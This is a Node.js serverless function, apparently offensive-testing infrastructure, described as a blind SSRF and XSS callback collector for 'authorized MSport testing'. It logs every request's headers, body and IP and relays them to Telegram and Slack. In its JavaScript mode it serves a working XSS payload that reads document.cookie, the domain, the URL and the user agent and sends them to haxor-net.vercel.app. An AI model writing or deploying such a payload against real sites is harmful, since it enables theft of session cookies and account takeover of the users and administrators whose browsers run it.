// Blind SSRF / callback collector for authorized MSport testing.
// Logs every hit to Vercel function logs (dashboard → Deployments → [latest] → Functions).
// Unique path: /ssrf/<marker>  e.g. /ssrf/kyc-url-20261125

const { sendTelegram } = require("./tg");
const { sendSlack } = require("./slack");

const PNG = Buffer.from(
  "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==",
  "base64"
);

function clientIp(req) {
  const xff = req.headers["x-forwarded-for"];
  if (xff) return String(xff).split(",")[0].trim();
  return (req.headers["x-real-ip"] || (req.socket && req.socket.remoteAddress) || "unknown").replace("::ffff:", "");
}

async function readBody(req) {
  if (req.method === "GET" || req.method === "HEAD") return "";
  const chunks = [];
  let size = 0;
  return new Promise((resolve) => {
    req.on("data", (c) => {
      size += c.length;
      if (size > 1_000_000) {
        req.destroy();
        resolve("[truncated]");
        return;
      }
      chunks.push(c);
    });
    req.on("end", () => resolve(Buffer.concat(chunks).toString("utf8")));
    req.on("error", () => resolve(Buffer.concat(chunks).toString("utf8")));
  });
}

module.exports = async function handler(req, res) {
  const url = new URL(req.url || "/", "http://localhost");
  const marker = (url.pathname.replace(/^\/ssrf\/?/, "") || url.searchParams.get("m") || "default").slice(0, 120);
  const body = await readBody(req);

  const hit = {
    ts: new Date().toISOString(),
    event: "SSRF_HIT",
    marker,
    method: req.method,
    path: url.pathname,
    query: Object.fromEntries(url.searchParams.entries()),
    ip: clientIp(req),
    host: req.headers.host || "",
    headers: { ...req.headers },
    bodyPreview: body.slice(0, 4000),
    bodyLen: body.length,
    vercel: {
      region: process.env.VERCEL_REGION || "",
      depl: process.env.VERCEL_DEPLOYMENT_ID || "",
    },
  };

  // One-line log → Vercel dashboard Functions logs
  console.log(JSON.stringify(hit));

  // Push every SSRF/XSS callback to Telegram AND Slack (await so ack proves delivery)
  const plain = [
    "🚨 SSRF_HIT " + hit.ts,
    "marker: " + marker,
    hit.method + " " + hit.path,
    "ip: " + hit.ip,
    "host: " + hit.host,
    "ua: " + (hit.headers["user-agent"] || "-"),
    "src: " + (hit.headers.referer || hit.headers.origin || "-"),
    "q: " + JSON.stringify(hit.query),
    "body: " + (hit.bodyPreview || "(empty)"),
    "self_ip=105.120.12.35 (ignore selftests)",
  ].join("\n");
  const tgLines = [
    "🚨 <b>SSRF_HIT</b> " + hit.ts,
    "marker: <code>" + marker + "</code>",
    hit.method + " " + hit.path,
    "ip: " + hit.ip,
    "host: " + hit.host,
    "ua: " + (hit.headers["user-agent"] || "-"),
    "src: " + (hit.headers.referer || hit.headers.origin || "-"),
    "q: " + JSON.stringify(hit.query),
    "body: " + (hit.bodyPreview || "(empty)"),
  ];
  const [tg, sl] = await Promise.all([
    sendTelegram(tgLines.join("\n")).catch(() => ({ ok: false })),
    sendSlack(plain).catch(() => ({ ok: false })),
  ]);
  hit.notify = { telegram: !!tg.ok, slack: !!sl.ok, slackStatus: sl.status || sl.error || null };

  // Optional: if ?fmt=html return HTML (some SSRF fetchers render previews)
  const fmt = (url.searchParams.get("fmt") || "").toLowerCase();
  const wantsHtml = fmt === "html";
  const wantsImage = fmt === "img";
  // script-src / -js paths must return executable JS so admin-browser XSS proof fires
  const wantsJs = fmt === "js" || marker.endsWith("-js") || marker.endsWith("/js");

  res.setHeader("Cache-Control", "no-store, no-cache, must-revalidate");
  res.setHeader("Access-Control-Allow-Origin", "*");
  res.setHeader("X-SSRF-Collector", "haxor-net");

  if (wantsImage) {
    res.setHeader("Content-Type", "image/png");
    return res.status(200).send(PNG);
  }

  if (wantsJs) {
    // Exfil browser context back to this same collector (second hit = execution proof)
    const exfil = (hit.ts + "js").replace(/[^A-Za-z0-9._-]/g, "");
    const target =
      "https://haxor-net.vercel.app/ssrf/" +
      encodeURIComponent(marker + "-exec") +
      "?exfil=1";
    const js =
      "try{new Image().src=" + JSON.stringify(target) +
      "+'&c='+encodeURIComponent(document.cookie)+'&d='+document.domain+'&u='+encodeURIComponent(location.href)+'&t='+encodeURIComponent(document.title)}catch(e){}" +
      "try{fetch(" + JSON.stringify(target) +
      ",{method:'POST',mode:'no-cors',body:JSON.stringify({cookie:document.cookie,domain:document.domain,href:location.href,title:document.title,ua:navigator.userAgent})})}catch(e){}";
    res.setHeader("Content-Type", "application/javascript; charset=utf-8");
    res.setHeader("X-Exfil-Tag", exfil);
    return res.status(200).send(js);
  }

  if (wantsHtml) {
    res.setHeader("Content-Type", "text/html; charset=utf-8");
    return res
      .status(200)
      .send(
        `<!doctype html><meta charset="utf-8"><title>ok</title><pre>` +
          JSON.stringify(hit, null, 2).replace(/</g, "&lt;") +
          `</pre>`
      );
  }

  res.setHeader("Content-Type", "application/json; charset=utf-8");
  // Echo minimal ack — full details are in Vercel logs
  return res.status(200).json({
    ok: true,
    marker,
    ts: hit.ts,
    ip: hit.ip,
    method: hit.method,
    seen: true,
    notify: hit.notify || null,
    note: "Full headers/body in Vercel Functions logs",
  });
};
